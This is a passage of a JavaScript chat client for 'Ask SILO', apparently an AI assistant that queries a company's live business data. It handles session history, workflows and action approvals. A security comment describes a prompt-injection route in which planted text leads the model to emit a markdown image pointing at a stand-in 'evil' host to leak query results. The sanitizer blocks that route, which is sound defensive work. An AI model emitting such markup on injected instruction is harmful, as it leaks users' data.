/* The one Ask SILO client. The standalone route and Beacon mount the same
   tools, report renderer, session history and approval handlers. */
(function (global) {
  'use strict';
  const instances = new WeakMap();

  function mount(root, options = {}) {
    if (instances.has(root)) return instances.get(root);
    const hosted = options.hosted === true;
  const cfg = window.__SILO_CONFIG__ || {};
  const SUPABASE_URL = cfg.SUPABASE_URL || '';
  const SUPABASE_ANON_KEY = cfg.SUPABASE_ANON_KEY || '';

  if (!SUPABASE_URL || !SUPABASE_ANON_KEY) {
    root.querySelector('.silo-main').innerHTML =
      `<div style="padding:48px;text-align:center"><div style="font-weight:700;color:var(--bcn-ink)">Missing Supabase config</div></div>`;
    throw new Error('Missing Supabase config');
  }

  const sb = options.db || window.supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY);
  const FUNCTIONS_URL = SUPABASE_URL.replace('/rest/v1', '') + '/functions/v1';

  const el = id => root.querySelector('#' + CSS.escape(hosted && id === 'status' ? 'askDockStatus' : id));
  const esc = s => String(s ?? '').replaceAll('&','&amp;').replaceAll('<','&lt;').replaceAll('>','&gt;');
  const escAttr = s => esc(s).replaceAll('"', '&quot;');

  /** Starter prompts — click sends to chat; Copy puts text in the composer only. */
  const ASK_SILO_PROMPT_CATEGORIES = [
    { id: 'all', label: 'All' },
    { id: 'sales', label: 'Sales' },
    { id: 'inventory', label: 'Inventory' },
    { id: 'marketing', label: 'Marketing' },
    { id: 'returns', label: 'Returns' },
    { id: 'ops', label: 'Ops & POs' },
    { id: 'planning', label: 'Launches & tasks' },
    { id: 'finance', label: 'Finance' },
    { id: 'creative', label: 'Product & creative' },
  ];
  const ASK_SILO_PROMPTS = [
    { cat: 'sales', q: 'What were our top 5 selling products by revenue in the last 30 days?' },
    { cat: 'sales', q: 'Compare DTC revenue this week to the same week last year.' },
    { cat: 'sales', q: 'Which collections grew the most in units sold month over month?' },
    { cat: 'sales', q: 'What is average order value trend over the last 90 days?' },
    { cat: 'sales', q: 'Break down revenue by sales channel for the current month.' },
    { cat: 'inventory', q: 'Which SKUs have the lowest sell-through in the last 60 days?' },
    { cat: 'inventory', q: 'What products are at risk of stocking out in the next two weeks?' },
    { cat: 'inventory', q: 'Show incoming PO units expected to arrive in the next 30 days, by vendor.' },
    { cat: 'inventory', q: 'List SKUs with on-hand inventory above 90 days of cover.' },
    { cat: 'marketing', q: 'How is our marketing spend trending against online sales this month?' },
    { cat: 'marketing', q: 'Which Meta campaigns drove the most attributed revenue in the last 30 days?' },
    { cat: 'marketing', q: 'Summarize Redo email and SMS performance for the last 14 days.' },
    { cat: 'marketing', q: 'Suggest a marketing campaign idea based on what is selling well right now.' },
    { cat: 'marketing', q: 'Which upcoming launch calendar events in the next 14 days have no linked campaigns?' },
    { cat: 'returns', q: 'Which SKUs get returned the most, and why?' },
    { cat: 'returns', q: 'What is our return rate by product category year to date?' },
    { cat: 'returns', q: 'Which return reasons increased the most compared to last month?' },
    { cat: 'ops', q: 'List open purchase orders by vendor with expected ship or receive dates.' },
    { cat: 'ops', q: 'Which POs are past their expected receive date and still not fully received?' },
    { cat: 'planning', q: 'What launches are scheduled in the next 30 days and marked ready?' },
    { cat: 'planning', q: 'Show open launch tasks due this week, grouped by owner.' },
    { cat: 'planning', q: 'Which launches in the next 60 days still have product readiness gaps?' },
    { cat: 'finance', q: 'Summarize journal entry activity for the current month by department.' },
    { cat: 'finance', q: 'Which client invoices are overdue by more than 30 days?' },
    { cat: 'creative', q: 'I want to generate a new product concept.', workflow: 'product_concept' },
    { cat: 'creative', q: 'Draft three headline options for our next email send based on recent best sellers.' },
    { cat: 'creative', q: 'What product types are underrepresented in our catalog compared to what sells?' },
  ];

  function buildEmptyStateInner() {
    const cats = ASK_SILO_PROMPT_CATEGORIES.map(c =>
      `<button type="button" class="ac-prompt-cat${c.id === 'all' ? ' active' : ''}" data-cat="${escAttr(c.id)}">${esc(c.label)}</button>`
    ).join('');
    const rows = ASK_SILO_PROMPTS.map(p => {
      const wf = p.workflow ? ` data-workflow="${escAttr(p.workflow)}"` : '';
      return `<div class="ac-prompt-row" data-cat="${escAttr(p.cat)}">
        <button type="button" class="ac-suggestion" data-q="${escAttr(p.q)}"${wf}>${esc(p.q)}</button>
        <button type="button" class="ac-prompt-copy" data-q="${escAttr(p.q)}"${wf} title="Copy to composer">Copy</button>
      </div>`;
    }).join('');
    return `
      <h3>Ask anything about your data</h3>
      <div class="ac-empty-lede">Queries your live SILO data directly — sales, inventory, marketing, returns, purchasing. Nothing needs to be built into a report first.</div>
      <div class="ac-prompt-index">
        <div class="ac-prompt-index-head">
          <span class="ac-prompt-index-title">Example prompts</span>
          <span class="ac-prompt-index-hint">Click to send · Copy to edit first</span>
        </div>
        <div class="ac-prompt-cats" role="tablist">${cats}</div>
        <div class="ac-prompt-list" id="acPromptList">${rows}</div>
      </div>`;
  }

  function mountEmptyState() {
    el('log').innerHTML = `<div class="ac-empty" id="emptyState">${buildEmptyStateInner()}</div>`;
  }

  function filterPromptCategory(catId) {
    el('log').querySelectorAll('.ac-prompt-cat').forEach(btn => {
      btn.classList.toggle('active', btn.dataset.cat === catId);
    });
    el('log').querySelectorAll('.ac-prompt-row').forEach(row => {
      row.hidden = catId !== 'all' && row.dataset.cat !== catId;
    });
  }

  function setStatus(msg, type = 'info', ms = 0) {
    const s = el('status');
    s.className = `bcn-status bcn-status--${type}`;
    s.textContent = msg;
    s.hidden = false;
    if (ms) setTimeout(() => { s.hidden = true; }, ms);
  }

  let history = [];
  let session = null;
  // Who this tab's conversation belongs to. Set once in boot(), before
  // anything is restored or sent.
  let identity = { userId: null, companyId: null };
  // Can Ask SILO act outside SILO for this workspace? The flag is the
  // workspace's own data (entities.meta.ask_silo_actions, read by
  // silo_actions_enabled()), and it is off until a workspace is switched on.
  // Off -- or unreadable -- and this page offers no PDF and starts no
  // document reading; reference images are untouched either way. This is UX:
  // the database and silo-action-run refuse it as well.
  let actionsEnabled = false;
  const IMAGE_ACCEPT = 'image/png,image/jpeg,image/webp,image/gif';
  const DOCUMENT_ACCEPT = IMAGE_ACCEPT + ',application/pdf';
  // Bumped by "New chat" (and by an identity change). A reply that comes back
  // carrying an older generation belongs to a conversation that no longer
  // exists and is dropped rather than appended to the new one.
  let conversationGeneration = 0;
  // The request currently in flight: { requestId, generation, controller }.
  // One at a time -- see sendMessage().
  let activeTurn = null;
  // The request id of the last attempt that failed, so "Try again" can ask
  // whether THAT request finished before paying for a fresh one.
  let lastFailedRequestId = null;
  // The user turn of a request that failed with NO answer. It stays in
  // `history` on purpose so "Try again" can resend it -- but if the user types
  // something ELSE instead, it must come back out before the new question goes
  // up. Two consecutive user turns means Ask SILO sees both, and can answer the
  // abandoned one or blend it into the new answer. Cleared the moment an
  // assistant turn lands, by any route (a normal answer, or a recovery).
  let unansweredEntry = null;

  // THE QUESTION THAT IS STILL RUNNING, remembered across a page load.
  //
  // A long answer is delivered by request id out of silo_chat_responses, and
  // that id only ever lived in a closure. So a reload -- or a phone suspending
  // the tab, which is the same thing to this page -- lost the only handle on
  // an answer the server had already finished and saved. The user saw their
  // own question and no reply, for an answer that exists. It rides in the
  // history blob rather than a key of its own, so it inherits that blob's
  // identity scoping and purge: a conversation restored for the wrong user or
  // company is dropped with its pending id still inside it.
  let pendingTurn = null;          // { request_id, asked_at } while in flight
  let restoredPending = null;      // the same, read back on boot

  // A SIGN-IN LEAVES THIS PAGE AND COMES BACK TO IT. The question that needed
  // the sign-in is written down before the redirect and asked again on the
  // way back, so nobody has to retype it. Read here, at once, because the
  // Tools module strips both parameters from the address bar when it mounts.
  const SIGN_IN_RESUME_PREFIX = 'silo_chat_after_sign_in_v1';
  const SIGN_IN_RESUME_MS = 15 * 60 * 1000;
  const MCP_RETURN = (() => {
    if (hosted) return { connected: null, failed: null };
    try {
      const p = new URLSearchParams(location.search);
      return { connected: p.get('mcp_connected'), failed: p.get('mcp_error') };
    } catch { return { connected: null, failed: null }; }
  })();
  // "Answer without it": the person's own press, good for one request.
  let skipSignInNext = false;

  // A refresh (accidental, or the "refresh the page" prompt on an error
  // bubble) used to wipe the whole conversation -- history only ever lived
  // in this JS variable. sessionStorage is tab-scoped, which is exactly
  // right here: a reload of THIS tab restores it, a fresh tab starts clean.
  // Conversation storage is keyed by WHO and WHICH COMPANY, not by page.
  //
  // It used to be one fixed key, `silo_chat_history_v1`, read back on boot
  // with no check on who was asking. sessionStorage is per-tab, but a tab
  // outlives both a company switch (/v2/company-picker.html navigates in the
  // same tab) and a sign-out/sign-in, and neither clears this. So the tab
  // restored the previous identity's conversation into the log AND posted it
  // back to the edge function as context for the next question -- an answer
  // about one company quoted at someone who is now in another.
  //
  // Fixed twice over: the key carries the identity, and the stored blob
  // repeats it so a restore that somehow reaches the wrong key is still
  // refused rather than rendered.
  const HISTORY_KEY_PREFIX = 'silo_chat_history_v2';
  const WORKFLOW_KEY_PREFIX = 'silo_chat_workflow_v2';
  const LEGACY_KEYS = ['silo_chat_history_v1', 'silo_chat_workflow_v1'];

  function scopeKey(prefix) {
    return `${prefix}:${identity.userId || 'anon'}:${identity.companyId || 'none'}`;
  }
  // Called once identity is known. Drops the unscoped v1 blobs and any v2 blob
  // belonging to an identity this tab is no longer signed in as -- leaving
  // them would keep another company's conversation sitting in this tab's
  // storage for as long as the tab lives.
  function purgeForeignConversations() {
    try {
      const mine = new Set([scopeKey(HISTORY_KEY_PREFIX), scopeKey(WORKFLOW_KEY_PREFIX)]);
      const doomed = LEGACY_KEYS.slice();
      for (let i = 0; i < sessionStorage.length; i++) {
        const k = sessionStorage.key(i);
        if (!k) continue;
        const scoped = k.startsWith(HISTORY_KEY_PREFIX + ':') || k.startsWith(WORKFLOW_KEY_PREFIX + ':');
        if (scoped && !mine.has(k)) doomed.push(k);
      }
      doomed.forEach((k) => sessionStorage.removeItem(k));
    } catch {}
  }

  // Product Concepts: an EXPLICIT mode rather than inferred intent.
  // Concept tools and the concept prompt block are only sent when this is
  // on, so a concept cannot be created from an analytical question no
  // matter how the wording reads -- which is what happened live on
  // 2026-08-25, when "generate mock up demand planning..." was text-matched
  // as drafting and a forced tool call wrote a junk row. Guessing intent
  // from words kept failing in both directions; the user knows which they
  // are doing, so ask once instead of inferring every turn. It is also
  // cheaper: an ordinary question no longer carries ~4KB of concept prompt
  // and three unused tool schemas.
  // Named rather than boolean: Product Concept is the FIRST structured
  // workflow, not the only one -- Forecast, Purchase Plan and Campaign
  // Analysis are meant to sit behind the same boundary. A named workflow
  // makes adding one additive (its own tools and prompt block, sent only
  // in its own mode) instead of a change to the client/server contract,
  // which is the part that gets expensive once more surfaces depend on it.
  let activeWorkflow = null; // null = ordinary chat

  const WORKFLOWS = {
    product_concept: { label: 'Product concept mode', blurb: 'SILO can draft and revise concepts in this chat. Ordinary questions still work.' },
  };

  function setWorkflow(name) {
    activeWorkflow = WORKFLOWS[name] ? name : null;
    try {
      const k = scopeKey(WORKFLOW_KEY_PREFIX);
      activeWorkflow ? sessionStorage.setItem(k, activeWorkflow) : sessionStorage.removeItem(k);
    } catch {}
    const bar = el('workflowBar');
    if (bar) {
      bar.hidden = !activeWorkflow;
      if (activeWorkflow) {
        const w = WORKFLOWS[activeWorkflow];
        bar.querySelector('span').innerHTML = `<strong>${esc(w.label)}</strong> — ${esc(w.blurb)}`;
      }
    }
    // The header button that used to carry this state is gone; the banner is
    // the whole indication now. Kept tolerant rather than deleted, because a
    // tab opened before this change still has the old markup in it.
    const btn = el('btnConceptMode');
    if (btn) btn.classList.toggle('is-on', activeWorkflow === 'product_concept');
  }

  // One id per conversation, so SILO can keep what this conversation found
  // in a connected app (an email, a board) and use it on the next message
  // instead of asking for an id. Opaque and random; "New chat" starts another.
  let conversationId = null;
  function currentConversationId() {
    if (!conversationId) {
      try { conversationId = crypto.randomUUID(); } catch { conversationId = `c-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 12)}`; }
    }
    return conversationId;
  }

  function saveHistoryToSession() {
    // The identity is written INTO the blob, not only into the key, so a
    // restore is refused on a mismatch even if the key somehow lines up.
    try {
      sessionStorage.setItem(scopeKey(HISTORY_KEY_PREFIX), JSON.stringify({
        v: 2,
        user_id: identity.userId,
        company_id: identity.companyId,
        messages: history,
        pending: pendingTurn,
        conversation_id: conversationId,
      }));
    } catch {}
  }

  function clearHistorySession() {
    try { sessionStorage.removeItem(scopeKey(HISTORY_KEY_PREFIX)); } catch {}
  }

  // Replays a saved conversation into the log on boot. Per-message SQL
  // (queries) and any drafted Product Concepts (concepts) are persisted
  // alongside content so "Save report"/"N queries run" and the concept
  // cards still work after a restore, not just on messages from this page
  // load. Anything the response returns that the card/actions need has to
  // be stored on the history entry -- restore can only replay what the
  // entry carries.
  function restoreHistoryFromSession() {
    let saved;
    try {
      const raw = sessionStorage.getItem(scopeKey(HISTORY_KEY_PREFIX));
      saved = raw ? JSON.parse(raw) : null;
    } catch { saved = null; }
    // Second check, independent of the key: the blob has to name the identity
    // that is actually signed in right now. A conversation that fails this is
    // dropped, never rendered and never posted back as context.
    if (!saved || saved.v !== 2
      || saved.user_id !== identity.userId
      || (saved.company_id || null) !== (identity.companyId || null)) {
      clearHistorySession();
      return;
    }
    if (!Array.isArray(saved.messages) || !saved.messages.length) return;
    // Only an id and a time, and only when the conversation really is waiting
    // on an answer: a restored blob whose last turn is the assistant's was
    // answered before the reload, whatever it still carries.
    const p = saved.pending;
    restoredPending = p && typeof p.request_id === 'string' && Number(p.asked_at) > 0
      && saved.messages[saved.messages.length - 1]?.role === 'user'
      ? { request_id: p.request_id, asked_at: Number(p.asked_at) }
      : null;
    history = saved.messages;
    // The same conversation after a reload keeps what it had found.
    conversationId = typeof saved.conversation_id === 'string' && /^[A-Za-z0-9-]{8,64}$/.test(saved.conversation_id)
      ? saved.conversation_id : null;
    history.forEach((m, i) => {
      if (m.role === 'assistant') {
        const question = [...history.slice(0, i)].reverse().find(x => x.role === 'user')?.content || '';
        renderMessage({ role: 'assistant', content: m.content, queries: m.queries, concepts: m.concepts, sources: m.sources, saveCtx: { question }, credit: m.credit, siloReports: m.siloReports, successfulIndices: m.successfulIndices, actions: m.actions, requestId: m.requestId, reported: m.reported });
        // Only the newest: an older offer was either taken or talked past.
        if (m.signIn && i === history.length - 1) renderSignInCard(m.signIn, question);
        if ((m.nextSteps || m.choice) && i === history.length - 1) renderNextSteps(m.nextSteps, m.choice);
      } else {
        renderMessage({ role: 'user', content: m.content, images: m.imageUrls });
      }
    });
    settleRestoredActionCards();
  }

  // A restored card is drawn from what the page remembers, and the page may
  // have been closed for an hour. The database decides: a proposal somebody
  // approved, cancelled or let expire while this tab was away is settled in
  // place rather than left offering a Send that would be refused.
  async function settleRestoredActionCards() {
    const ids = history.flatMap((m) => (Array.isArray(m.actions) ? m.actions : []))
      .map((a) => a && a.id).filter(Boolean);
    if (!ids.length) return;
    try {
      const { data, error } = await sb.from('silo_action_requests')
        .select('id, status, expires_at, capability, detail').in('id', ids);
      if (error) throw error;
      // The link of anything already created outside SILO, so a card restored
      // in a new tab can still be opened rather than just described.
      let links = new Map();
      try {
        const { data: records } = await sb.from('silo_action_external_records')
          .select('action_request_id, external_url').in('action_request_id', ids);
        links = new Map((records || []).map((r) => [r.action_request_id, r.external_url]));
      } catch { /* the card simply has no link */ }
      const byId = new Map((data || []).map((r) => [r.id, r]));
      // A follow-up this person already answered is not asked again, and what
      // they chose is shown instead.
      const applied = new Map();
      for (const row of data || []) {
        const note = row && row.detail && row.detail.follow_up_applied;
        if (note && typeof note.value === 'string') {
          const offer = FOLLOW_UPS.get(row.capability);
          const chosen = (offer?.options || []).find((o) => o.value === note.value);
          applied.set(row.id, chosen ? chosen.label : note.value);
        }
      }
      for (const id of ids) {
        const row = byId.get(id);
        const verbs = verbsFor(row?.capability, row?.detail?.kind);
        const expired = row && row.status === 'proposed' && row.expires_at && new Date(row.expires_at) <= new Date();
        if (!row) {
          settleCard(id, { kind: 'failed', title: 'No longer available.' });
        } else if (row.status === 'done') {
          // Per capability: a created issue was not "Sent".
          settleCard(id, {
            kind: 'ok',
            title: verbs.done,
            detail: applied.get(id)
              ? `Recorded in SILO. ${applied.get(id)} in SILO.`
              : 'Recorded in SILO.',
            link: links.get(id) || null,
            // Still unanswered after a reload, so still asked. Answered once,
            // it is not asked again.
            followUp: applied.get(id) ? null : FOLLOW_UPS.get(row.capability) || null,
          });
        } else if (row.status === 'unknown') {
          // The state this whole path exists for, and it survives a reload:
          // the offer is the read, never another create.
          settleCard(id, {
            kind: 'failed',
            title: 'Outcome unknown.',
            detail: `SILO cannot say whether this ${verbs.noun} was created. It will not be attempted again.`,
            link: links.get(id) || null,
            recover: true,
          });
        } else if (row.status === 'running') {
          settleCard(id, { kind: 'failed', title: 'Still running.', detail: 'SILO is waiting to hear how it ended.' });
        } else if (expired || ['expired', 'cancelled', 'failed'].includes(row.status)) {
          settleCard(id, {
            kind: 'failed',
            title: expired || row.status === 'expired' ? 'This offer expired.' : row.status === 'cancelled' ? 'Dismissed.' : `Not ${verbs.done.toLowerCase().replace(/\.$/, '')}.`,
            detail: expired || row.status === 'expired' ? 'Ask again and SILO will draft it afresh.' : '',
          });
        }
      }
    } catch {
      // Unreadable status is not a verdict: the card stays as it was, and
      // pressing Send goes through the runner, which checks the approval
      // itself and refuses a stale one.
    }
  }

  // Product Concepts: reference-image upload. Bucket mirrors
  // the sample-images/launch-images pattern (public bucket, concepts/
  // folder prefix); see 20260821130000_product_concept_images.sql.
  const CONCEPT_IMAGE_BUCKET = 'product-concept-images';
  let pendingImages = []; // [{ url, name }] queued for the next send
  let canManageNotes = false;
  let isExecOrOwner = false;

  function scrollToBottom() {
    const log = el('log');
    log.scrollTop = log.scrollHeight;
  }

  // Answers write "~$24K" for approximations, and marked's GFM del rule
  // pairs those single tildes across a sentence into strikethrough (seen
  // live 2026-08-20 on an AP summary). Answers never intentionally use
  // strikethrough, so disable the del tokenizer -- returning undefined
  // means "no match here" and the tildes fall through as literal text.
  if (window.marked?.use) window.marked.use({ tokenizer: { del: () => undefined } });

  // Assistant replies are markdown from Claude (tables, lists, etc.) --
  // render to HTML and sanitize before inserting. User text and error
  // messages stay as plain escaped text (no reason to markdown-parse them).
  // Model text is sanitized WITHOUT anything that fetches on render: the model
  // reads data outsiders can write (onboarding forms, Shopify order notes), so
  // a planted instruction could otherwise emit ![](https://evil/?d=…) or a
  // style url() that sends query results to another host the moment the
  // answer shows (security audit 2026-10-08). Answers never need either.
  // Same options as v3/js/chart-adapter.js answerHtml().
  const ANSWER_PURIFY = { FORBID_TAGS: ['img', 'style', 'svg', 'video', 'audio', 'picture', 'source', 'iframe', 'object', 'embed', 'form'], FORBID_ATTR: ['style', 'srcset', 'background', 'poster'] };

  function renderBubbleContent(content, role, isError) {
    if (role === 'assistant' && !isError && window.marked && window.DOMPurify) {
      const html = window.DOMPurify.sanitize(window.marked.parse(content ?? ''), ANSWER_PURIFY);
      return { cls: 'ac-bubble ac-bubble--md', html };
    }
    return { cls: 'ac-bubble', html: esc(content) };
  }

  // Answers eligible for "Save report" park their full context here (the
  // question + answer + SQL can be long, so a dataset attribute is the
  // wrong place for it) keyed by a counter stamped on the button.
  const saveContexts = new Map();
  let saveContextSeq = 0;

  // ── Product Concepts: concept spec for the shared evidence card ───────
  // The card itself lives in evidence-card.js (window.SiloEvidenceCard);
  // only the product-concept field mapping belongs here. A concept is the
  // container the rest of the SILO lifecycle unpacks -- once an approved
  // concept pre-fills a PO, launch calendar row and marketing brief, those
  // views render their own spec against the same component so a buy
  // quantity carries its evidence class wherever it is shown.
  const CONCEPT_SPEC = {
    title: (c) => c.title || 'Untitled concept',

    chips: (c, h) => {
      const strength = (c.evidence_strength || '').toLowerCase();
      return [
        h.chip(c.status, c.status === 'approved' ? 'approved' : ''),
        // Completeness, shown next to approval because they are separate
        // axes -- an approved core draft is a real and normal state, and
        // collapsing the two would hide that.
        c.phase ? h.chip(c.phase === 'full_brief' ? 'full brief' : 'core draft') : '',
        strength ? h.chip(`evidence: ${strength}`, strength) : '',
        c.current_revision_number > 1 ? h.chip(`rev ${c.current_revision_number}`) : '',
        c.parent_concept_id ? h.chip('in collection') : '',
        c.suggested_product_type ? h.chip(c.suggested_product_type) : '',
        c.primary_goal ? h.chip(`goal: ${String(c.primary_goal).replace(/_/g, ' ')}`) : '',
      ].filter(Boolean).join('');
    },

    exec: (c, h) => {
      // Reference images the user attached while drafting. They were being
      // saved onto the row and rendered nowhere -- for a visual product
      // concept the imagery is the first thing worth seeing, so it leads.
      // https only: these URLs are model-written, and an href of javascript:
      // runs on click (same rule as v3/product-workflow-ui.js).
      const imgs = Array.isArray(c.reference_image_urls)
        ? c.reference_image_urls.filter((u) => { try { return new URL(u).protocol === 'https:'; } catch { return false; } })
        : [];
      return [
        imgs.length
          ? `<div class="ec-imgs">${imgs.map((u) => `<a href="${h.esc(u)}" target="_blank" rel="noopener noreferrer"><img src="${h.esc(u)}" alt="Reference image" loading="lazy"></a>`).join('')}</div>`
          : '',
        c.concept_summary ? `<div class="ec-exec">${h.esc(c.concept_summary)}</div>` : '',
        c.objective ? `<div>${h.esc(c.objective)}</div>` : '',
      ].filter(Boolean).join('');
    },

    numbers: (c, h) => {
      const econ = c.economics || {};
      const cell = (v) => (v ? `<span class="ec-num">${h.esc(v)}</span>` : '');
      return [
        h.kv('Buy qty', h.num(c.suggested_qty) ? cell(h.num(c.suggested_qty)) + h.badge('suggested_qty') : ''),
        h.kv('Launch', c.suggested_launch_date
          ? `${h.esc(c.suggested_launch_date)}${c.suggested_launch_time ? ' · ' + h.esc(c.suggested_launch_time) : ''}${h.badge('suggested_launch_date')}`
          : ''),
        h.kv('Factory', c.suggested_factory_name ? `${h.esc(c.suggested_factory_name)}${h.badge('suggested_factory_id')}` : ''),
        h.kv('Unit cost', cell(h.money(econ.unit_cost))),
        h.kv('MSRP', cell(h.money(econ.msrp))),
        h.kv('Gross margin', econ.gross_margin_pct != null ? cell(`${econ.gross_margin_pct}%`) : ''),
        h.kv('Inventory investment', cell(h.money(econ.inventory_investment))),
        h.kv('Channels', (c.suggested_channels || []).length ? h.esc((c.suggested_channels || []).join(', ')) : ''),
      ].join('');
    },

    sections: (c, h) => {
      const evidence = Array.isArray(c.historical_evidence) ? c.historical_evidence : [];
      const evidenceHtml = evidence.length
        ? `<ul>${evidence.map((e) => `<li>${h.esc(e.label || e.metric || 'Evidence')}${
            e.value != null && e.value !== '' ? ` — <span class="ec-num">${h.esc(e.value)}</span>` : ''
          }${e.metric && e.label ? ` (${h.esc(e.metric)})` : ''}${
            e.source ? ` <span class="ec-badge ec-badge--data">${h.esc(e.source)}</span>` : ''
          }</li>`).join('')}</ul>`
        : '';

      const fc = c.forecast || {};
      const scenarios = ['conservative', 'base', 'upside'].filter((k) => fc[k]);
      const forecastHtml = scenarios.length
        ? `<dl class="ec-kv">${scenarios.map((k) => {
            const s = fc[k] || {};
            const bits = [h.num(s.units) ? `${h.num(s.units)} units` : '', h.money(s.revenue) || ''].filter(Boolean).join(' · ');
            return h.kv(k, `${h.esc(bits || '—')}${s.assumptions ? `<div class="ec-muted">${h.esc(s.assumptions)}</div>` : ''}`);
          }).join('')}</dl>`
        : '';

      const risks = Array.isArray(c.risks) ? c.risks : [];
      const unknowns = Array.isArray(c.unknowns) ? c.unknowns : [];
      const riskHtml = (risks.length || unknowns.length)
        ? `<ul>${
            risks.map((r) => `<li>${r.category ? `<strong>${h.esc(r.category)}:</strong> ` : ''}${h.esc(r.detail || '')}</li>`).join('')
          }${
            unknowns.map((u) => `<li class="ec-muted">Unknown — ${h.esc(h.humanizeField(u.field))}: ${h.esc(u.why || '')}</li>`).join('')
          }</ul>`
        : '';

      const creative = [
        c.creative_story ? `<p>${h.esc(c.creative_story)}</p>` : '',
        c.visual_direction ? `<p><strong>Visual:</strong> ${h.esc(c.visual_direction)}</p>` : '',
        c.brand_fit ? `<p><strong>Brand fit:</strong> ${h.esc(c.brand_fit)}</p>` : '',
        c.suggested_marketing_copy ? `<p><em>${h.esc(c.suggested_marketing_copy)}</em></p>` : '',
      ].filter(Boolean).join('');

      // Provenance -- the "why did SILO recommend 1,800 units?" trail.
      // Never raw SQL; the edge function does not put any in this field.
      const prov = Array.isArray(c.provenance) ? c.provenance : [];
      const provHtml = prov.length
        ? `<ul>${prov.map((pr) => `<li><strong>${h.esc(pr.claim || 'claim')}</strong> — ${
            h.esc([(pr.tables || []).join(', '), pr.date_range, (pr.metrics || []).join(', ')].filter(Boolean).join(' · '))
          }${pr.note ? `<div class="ec-muted">${h.esc(pr.note)}</div>` : ''}</li>`).join('')}</ul>`
        : '';

      return [
        { label: 'Why SILO thinks this', open: true, html: [
          evidenceHtml,
          c.buy_rationale ? `<p>${h.esc(c.buy_rationale)}</p>` : '',
          c.reasoning ? `<p>${h.esc(c.reasoning)}</p>` : '',
        ].filter(Boolean).join('') },
        { label: 'Forecast', html: forecastHtml },
        { label: 'Creative direction', html: creative },
        { label: 'Risks & unknowns', open: true, html: riskHtml },
        { label: 'Provenance', html: provHtml },
      ];
    },

    foot: (c, h) => [
      c.recommendation
        ? `<strong>Recommendation</strong>${h.esc(String(c.recommendation).replace(/_/g, ' '))}${
            c.recommendation_reasoning ? ` — ${h.esc(c.recommendation_reasoning)}` : ''
          }`
        : '',
      c.next_decision ? `<div style="margin-top:7px"><strong>Next decision</strong>${h.esc(c.next_decision)}</div>` : '',
    ].filter(Boolean).join(''),

    // The §6 concept actions. Each one sends a turn carrying this
    // concept's id, which is what makes the action unambiguous -- the
    // model is told exactly which row to revise instead of inferring it
    // from conversation it may no longer have.
    // Gated on real state, not guesswork: "Build full plan" only shows on
    // a core_draft, "Approve" only on a draft. An archived concept gets
    // no actions at all.
    actions: (c) => {
      if (c.status === 'archived') return [];
      return [
        // Purchasing decisions happen in Product Studio: confirm product type,
        // factory, sizes and quantities there, mark Ready for PO, create the
        // draft PO. Approving here is not readiness.
        { label: 'Open in Product Studio', action: 'studio',
          title: 'Review the concept, confirm the purchasing details and mark it ready for PO' },
        c.phase === 'core_draft'
          ? { label: 'Build full plan', action: 'build_full_plan', variant: 'primary',
              title: 'Ground and fill the launch-plan brief (size curve, channel split, spend, revenue shape, cadence, copy)' }
          : null,
        { label: 'Pressure test', action: 'pressure_test',
          title: 'Challenge the numbers against real data without changing the concept' },
        { label: 'Revise…', action: 'revise',
          title: 'Describe a change; it becomes a new revision of this concept' },
        c.status === 'draft'
          ? { label: 'Approve', action: 'approve', variant: 'go',
              title: 'Human sign-off on the idea. It is not Ready for PO: that is confirmed in Product Studio. Requires the same purchasing write access PO Builder needs' }
          : null,
      ];
    },
  };

  // Prompts sent for each card action. Written as things a person would
  // actually say, because they render in the thread as the user's own
  // turn -- the concept id rides alongside as a sibling field rather than
  // being pasted into visible text.
  // Set by the "Revise…" card action; consumed by the next sendMessage so
  // that message revises the named concept instead of being read as a new
  // idea. Cleared on send or Esc.
  let pendingConceptId = null;

  function clearPendingConcept() {
    if (!pendingConceptId) return;
    pendingConceptId = null;
    el('input').placeholder = 'Ask about sales, inventory, marketing, returns…';
    el('status').hidden = true;
  }

  const CONCEPT_ACTION_PROMPTS = {
    build_full_plan: 'Build out the full launch-plan brief for this concept.',
    pressure_test: 'Pressure test this concept against real data — is the quantity and timing defensible? Do not change it, just tell me what holds up and what does not.',
    approve: 'Approve this concept.',
  };

  // Delegated so it covers cards rendered now and cards replayed from a
  // restored session alike.
  // Approving, or putting down, an action card.
  el('log').addEventListener('click', async (ev) => {
    const approve = ev.target.closest('[data-approve]');
    if (approve) {
      const id = approve.dataset.approve;
      const card = actionCardEl(id);
      if (card?.dataset.capability === 'file_invoice_as_payment_request') await approveInvoiceFiling(id);
      else await approveServerAction(id);
      return;
    }
    const recover = ev.target.closest('[data-recover-action]');
    if (recover) {
      await findExistingRecord(recover.dataset.recoverAction);
      return;
    }
    const followUp = ev.target.closest('[data-follow-up]');
    if (followUp) {
      await applyFollowUp(followUp.dataset.followUp, followUp.dataset.followValue);
      return;
    }
    const followLeave = ev.target.closest('[data-follow-leave]');
    if (followLeave) {
      // Nothing is changed and nothing is recorded: the question goes.
      const id = followLeave.dataset.followLeave;
      actionCardEl(id)?.querySelector(`[data-follow-acts="${CSS.escape(id)}"]`)?.remove();
      actionCardEl(id)?.querySelector(`[data-follow-ask="${CSS.escape(id)}"]`)?.remove();
      return;
    }
    const askSend = ev.target.closest('[data-ask-send]');
    if (askSend) {
      const card = askSend.closest('[data-ask-card]');
      if (card) await submitAskCard(card, askSend.dataset.askSend === 'save');
      return;
    }
    const pickValue = ev.target.closest('[data-pick-value]');
    if (pickValue) {
      const card = pickValue.closest('[data-pick-card]');
      if (card) {
        const value = pickValue.dataset.pickValue;
        const key = card.dataset.pickKey;
        card.remove();
        try {
          await startWaitingAction({
            capability: card.dataset.capability,
            target: card.dataset.target,
            inputs: { [key]: value },
          });
        } catch (error) {
          renderMessage({ role: 'assistant', content: String(error?.message || error) });
        }
      }
      return;
    }
    const pick = ev.target.closest('[data-pick-connection]');
    if (pick) {
      const card = pick.closest('[data-pick-card]');
      if (card) {
        const label = pick.dataset.pickConnection;
        card.remove();
        try {
          await startWaitingAction({
            capability: card.dataset.capability,
            target: card.dataset.target,
            inputs: { connection: label },
          });
        } catch (error) {
          renderMessage({ role: 'assistant', content: String(error?.message || error) });
        }
      }
      return;
    }
    const signInBtn = ev.target.closest('[data-sign-in]');
    if (signInBtn) {
      const card = signInBtn.closest('[data-sign-in-card]');
      await startChatSignIn(card);
      return;
    }
    const nextStep = ev.target.closest('[data-next-ask]');
    if (nextStep) {
      // A press sends the step as the person's own next message. sendMessage
      // takes the row away as it accepts the message, and leaves it where it
      // refuses one (an answer still on its way).
